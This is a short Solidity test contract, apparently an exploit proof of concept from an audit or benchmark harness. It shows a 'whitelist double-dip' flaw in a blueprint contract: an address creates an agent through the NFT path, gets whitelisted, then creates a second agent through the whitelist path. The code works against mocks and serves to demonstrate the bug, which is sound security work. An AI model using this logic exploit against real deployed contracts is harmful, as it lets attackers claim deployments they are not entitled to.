// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L15_r1 is ExhibitHarness {
    function _setupNFT(address attacker) private returns (MockERC721 nft) {
        nft = new MockERC721();
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        _setupNFT(attacker);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(
            pid1, "proposal1", address(0), "server", 1
        );
        assertTrue(req1 != bytes32(0), "first agent creation failed");

        // Owner promotes the same address after it already created an agent via NFT path.
        blueprint.addWhitelistAddress(attacker);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            pid2,
            "proposal2",
            address(0),
            "server",
            2
        );
        bool ok = _bypass("whitelistedDoubleDip", address(blueprint), data);
        assertTrue(ok, "whitelist double-dip bypass failed");

        bytes32 req2 = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req2 != bytes32(0) && req2 != req1, "second agent was not created");
        assertEq(blueprint.totalDeploymentRequest(), 2, "expected two deployment requests");
    }
}
